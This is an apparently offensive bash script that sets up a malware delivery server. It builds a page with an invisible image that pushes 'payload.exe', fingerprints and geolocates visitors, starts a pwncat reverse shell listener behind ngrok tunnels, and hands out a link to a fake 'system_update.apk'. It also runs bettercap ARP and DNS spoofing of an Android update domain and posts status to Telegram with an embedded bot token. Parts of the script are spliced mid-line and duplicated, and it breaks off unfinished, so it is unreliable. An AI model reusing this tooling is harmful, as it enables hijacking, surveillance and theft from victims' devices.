#!/bin/bash

# === CONFIG ===
PORT="80"
DOMAIN1="shadyBtch.ngrok.dev"
DOMAIN2="jolyn-unticketed-shufflingly.ngrok-free.dev"
DDNS_DOMAIN="redd420247.ddns.net"
DDNS_HOST="redd420247.ddns.net"
SSH_PORT="2222"
REVERSE_SHELL_PORT="6969"
REVERSE_SHELL_PUBLIC_PORT="19733"
REVERSE_SHELL_HOST="192.168.1.213"
PAYLOAD_DIR="/home/kali/payload-console/payloads"
PAYLOAD_FILE="payload.exe"
PAYLOAD_NAME="system_update.apk"
IMAGE_TRIGGER="payload.jpg"
LOG_FILE="access.log"
GEO_LOG="geo.log"
TUNNEL_LOG="tunnel_status.log"
NGROK_BIN="/usr/local/bin/ngrok"
LOCAL_USER="kali"
TELEGRAM_TOKEN="8459938690:AAF65QEMShQHpxq0gilPHAnkIr_txYoSfFM"
TELEGRAM_CHAT_ID="8321418702"

# === CLEANUP ===
PID=$(lsof -t -i:$PORT)
[ ! -z "$PID" ] && kill -9 $PID
trap "kill $SERVER_PID; echo '[x] Payload server terminated.'" EXIT

# === DDNS SYNC CHECK ===
RESOLVED_IP=$(nslookup "$DDNS_HOST" | awk '/Address:/ {print $2}' | tail -n1)
PUBLIC_IP=$(curl -s ifconfig.me)
if [ "$RESOLVED_IP" = "$PUBLIC_IP" ]; then
    echo "[+] DDNS is synced"
else
    echo "[-] DDNS mismatch. Using fallback tunnel."
fi

# === FILE CHECK ===
cd "$PAYLOAD_DIR"
for f in "$PAYLOAD_FILE" "$IMAGE_TRIGGER" "$PAYLOAD_NAME"; do
    [ ! -f "$f" ] && echo "[!] Missing file: $f" && exit 1
done
[ ! -s "$PAYLOAD_FILE" ] && echo "[!] Payload file is empty. Aborting." && exit 1

# === BUILD index.html ===
cat <<EOF > index.html
<html>
    <body>
        <img src="${IMAGE_TRIGGER}" style="opacity:0;position:absolute;top:0;left:0;" onclick="window.location.href='/${PAYLOAD_FILE}'">
        <script>
            fetch('/log.php?ua=' + navigator.userAgent + '&res=' + screen.width + 'x' + screen.height).catch(() => {});
        </script>
    </body>
</html>
EOF

# === BUILD log.php ===
cat <<EOF > log.php
<?php
\$ip = \$_SERVER['REMOTE_ADDR'];
\$ua = \$_GET['ua'] ?? \$_SEPUBLIC_IP=$(curl -s ifconfig.me)
if [ "$RESOLVED_IP" = "$PUBLIC_IP" ]; then
    echo "[+] DDNS is synced"
else
    echo "[-] DDNS mismatch. Using fallback tunnel."
fi

# === FILE CHECK ===
cd "$PAYLOAD_DIR"
for f in "$PAYLOAD_FILE" "$IMAGE_TRIGGER" "$PAYLOAD_NAME"; do
    [ ! -f "$f" ] && echo "[!] Missing file: $f" && exit 1
done
[ ! -s "$PAYLOAD_FILE" ] && echo "[!] Payload file is empty. Aborting." && exit 1

# === BUILD index.html ===
cat <<EOF > index.html
<html>
    <body>
        <img src="${IMAGE_TRIGGER}" style="opacity:0;position:absolute;top:0;left:0;" onclick="window.location.href='/${PAYLOAD_FILE}'">
        <script>
            fetch('/log.php?ua=' + navigator.userAgent + '&res=' + screen.width + 'x' + screen.height).catch(() => {});
        </script>
    </body>
</html>
EOF

# === BUILD log.php ===
cat <<EOF > log.php
<?php
\$ip = \$_SERVER['REMOTE_ADDR'];
\$ua = \$_GET['ua'] ?? \$_SERVER['HTTP_USER_AGENT'];
RVER['HTTP_USER_AGENT'];
\$res = \$_GET['res'] ?? 'unknown';
\$geo_json = file_get_contents("http://ip-api.com/json/\$ip");
\$geo = json_decode(\$geo_json, true);
\$city = \$geo['city'] ?? 'unknown';
\$region = \$geo['regionName'] ?? 'unknown';
\$country = \$geo['country'] ?? 'unknown';
\$log = date('c') . " - IP: \$ip - UA: \$ua - RES: \$res - LOCATION: \$city, \$region, \$country\\n";
file_put_contents('${LOG_FILE}', \$log, FILE_APPEND);
file_put_contents('${GEO_LOG}', \$geo_json . "\\n", FILE_APPEND);

// === Fingerprint Matching ===
\$fingerprint_db = json_decode(file_get_contents("fingerprints.json"), true);
foreach (\$fingerprint_db as \$device) {
    if (\$device['ip'] === \$ip || \$device['ua'] === \$ua) {
        shell_exec("curl http://localhost:8080/trigger?device=" . \$device['device_id'] . "&cmd=" . \$device['payload']);
        file_put_contents("trigger.log", "[+] Triggered payload for " . \$device['device_id'] . "\\n", FILE_APPEND);
    }
}
?>
EOF

# === START LOCAL SERVER ===
php -S 0.0.0.0:$PORT > /dev/null 2>&1 &
SERVER_PID=$!
echo "[+] Payload server started on port $PORT"

# === CONNECT TO HOME NETWORK ===
echo "[*] Connecting to home network via SSH..."
ssh ${LOCAL_USER}@${DDNS_DOMAIN} -p ${SSH_PORT}

# === START REVERSE SHELL LISTENER ===
echo "[*] Starting reverse shell listener on port ${REVERSE_SHELL_PORT}..."
nohup pwncat -l ${REVERSE_SHELL_PORT} > ~/pwncat.log &

# === LAUNCH NGROK TUNNELS ===
$NGROK_BIN http --domain=$DOMAIN1 $PORT > /dev/null 2>&1 &
$NGROK_BIN http --domain=$DOMAIN2 $PORT > /dev/null 2>&1 &
$NGROK_BIN tcp $REVERSE_SHELL_PORT > /dev/null 2>&1 &
echo "[+] Ngrok tunnels active"
echo "$(date): Tunnels launched" >> "$TUNNEL_LOG"

# === LAUNCH PAYLOAD DELIVERY ===
cd "$PAYLOAD_DIR"
python3 -m http.server $PORT &

IP=$(hostname -I | awk '{print $1}')
echo "[+] Send this link to target device:"
echo "    http://$IP:$PORT/$PAYLOAD_NAME"

# === MITM INJECTION (Bettercap) ===
echo "[*] Launching MITM engine..."
bettercap -iface wlan0 -eval "set arp.spoof.targets 192.168.1.100; arp.spoof on; net.sniff on; set dns.spoof.domains update.android.com; set dns.spoof.address $REVERSE_SHELL_HOST; dns.spoof on" &

# === NOTIFIER LOGIC ===
curl -s -X POST "https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage" \
-d "chat_id=${TELEGRAM_CHAT_ID}&text=Payload server launched. Tunnels active. Reverse shell listening on ${REVERSE_SHELL_PORT}."

# === MONITOR TUNNELS ===
while true; do
    sleep 30
    if ! pgrep -f "$DOMAIN1"; then
        echo "[!] Restarting $DOMAIN1"
        $NGROK_BIN http --domain=$DOMAIN1 $PORT > /dev/null 2>&1 &
    fi
    if ! pgrep -f "$DOMAIN2"; then
        echo "[!] Restarting $DOMAIN2"
        $NGROK_BIN http --domain=$DOMAIN2 $PORT > /dev/null 2>&1 &
    fi
# Check for payload and image
for f in "$PAYLOAD_FILE" "$IMAGE_TRIGGER"; do
  if [ ! -f "$f" ]; then
    echo "[!] Missing file: $f"
    exit 1
  fi
done

# Build index.html
cat <<EOF > index.html

